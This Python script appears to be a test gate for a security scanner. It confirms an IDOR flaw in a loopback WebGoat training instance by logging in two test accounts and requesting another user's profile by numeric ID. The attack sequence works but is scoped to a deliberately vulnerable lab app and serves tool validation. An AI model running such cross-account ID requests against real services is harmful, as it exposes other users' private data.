"""Phase 1 gate: authenticated IDOR confirmation on WebGoat (not our app).

Loopback only. Two canary WebGoat accounts; both enter the IDOR lesson
(lesson login tom/cat, the lesson's seeded low-privilege user).
Control: tom reads own profile (/IDOR/profile -> Tom Cat, userId 2342384).
Attack: attacker session reads another user's profile by id
(/IDOR/profile/2342388 -> Buffalo Bill). Marker leak = confirmed.
Evidence JSON + hash -> benchmarks/independent/raw/phase1-webgoat-gate.json.
Jar deleted by caller after capture.
"""
import hashlib
import json
import os
import sys
import urllib.parse
import urllib.request
import urllib.error

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from aegisops import idor

BASE = "http://127.0.0.1:8080/WebGoat"
OWNER = ("aegis-owner", "OwnerPass1")
ATTACKER = ("aegis-attacker", "Attacker1")


def register(username, password):
    data = urllib.parse.urlencode(
        {"username": username, "password": password,
         "matchingPassword": password, "agree": "agree"}).encode()
    req = urllib.request.Request(
        BASE + "/register.mvc", data=data, method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code


def lesson_login(pool, acct):
    pool.request(acct, "GET", "/IDOR.lesson")
    status, _h, body = idor._http(
        "POST", BASE + "/IDOR/login", headers={
            **acct.headers(),
            "Content-Type": "application/x-www-form-urlencoded"},
        body=None) if False else (None, None, None)
    # form-encoded lesson login
    data = urllib.parse.urlencode(
        {"username": "tom", "password": "cat"}).encode()
    req = urllib.request.Request(
        BASE + "/IDOR/login", data=data, method="POST",
        headers={**acct.headers(),
                 "Content-Type": "application/x-www-form-urlencoded"})
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.status, r.read().decode("utf-8", "replace")


def main():
    link = idor.ProjectLink(repo_path="", staging_url=BASE,
                            framework="spring (WebGoat, foreign app)")
    ctx = idor.prove_ownership(link, allow_loopback_lab=True)
    print("register owner:", register(*OWNER))
    print("register attacker:", register(*ATTACKER))
    pool = idor.AccountPool(BASE, login_path="/login", login_style="form")
    owner = pool.add(OWNER[0], OWNER[1], "user")
    attacker = pool.add(ATTACKER[0], ATTACKER[1], "user")
    print("login owner:", pool.login(owner),
          "login attacker:", pool.login(attacker))
    print("lesson login owner:", lesson_login(pool, owner)[0])
    print("lesson login attacker:", lesson_login(pool, attacker)[0])

    c_status, _h, c_body = pool.request(owner, "GET", "/IDOR/profile")
    control_ok = c_status == 200 and "Tom Cat" in c_body
    print("control own profile:", c_status, c_body[:200])
    a_status, _h, a_body = pool.request(attacker, "GET",
                                        "/IDOR/profile/2342388")
    print("attack other profile:", a_status, a_body[:300])
    if control_ok and a_status == 200 and "Buffalo Bill" in a_body:
        state = "confirmed"
    elif control_ok and a_status in (401, 403, 404):
        state = "clean"
    elif not control_ok:
        state = "not-tested"
    else:
        state = "suspected"
    finding = idor.Finding(
        endpoint={"method": "GET", "path": "/IDOR/profile/:id"},
        state=state, title="IDOR/BOLA: GET /IDOR/profile/:id (WebGoat)",
        control=f"owner tom GET /IDOR/profile -> {c_status} (Tom Cat)",
        attack=f"attacker GET /IDOR/profile/2342388 -> {a_status} "
               "(Buffalo Bill marker leaked)" if "Buffalo Bill" in a_body
               else f"attacker GET /IDOR/profile/2342388 -> {a_status}")
    finding.evidence = finding.control + "; " + finding.attack
    print(f"[{state}] {finding.evidence}")

    doc = {"target": "WebGoat 2023.4 (foreign app, loopback)",
           "jar_sha256": "db37949d79a5926d6b67c321af387ca17f7fbe590840bc8bcfd1caeb38303bb4",
           "endpoint": "/IDOR/profile/:id", "finding": finding.to_dict()}
    blob = json.dumps(doc, indent=2, sort_keys=True)
    out = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                       "benchmarks", "independent", "raw",
                       "phase1-webgoat-gate.json")
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with open(out, "w") as fh:
        fh.write(blob)
    print("gate evidence sha256:", hashlib.sha256(blob.encode()).hexdigest())
    return 0 if state == "confirmed" else 1


if __name__ == "__main__":
    raise SystemExit(main())
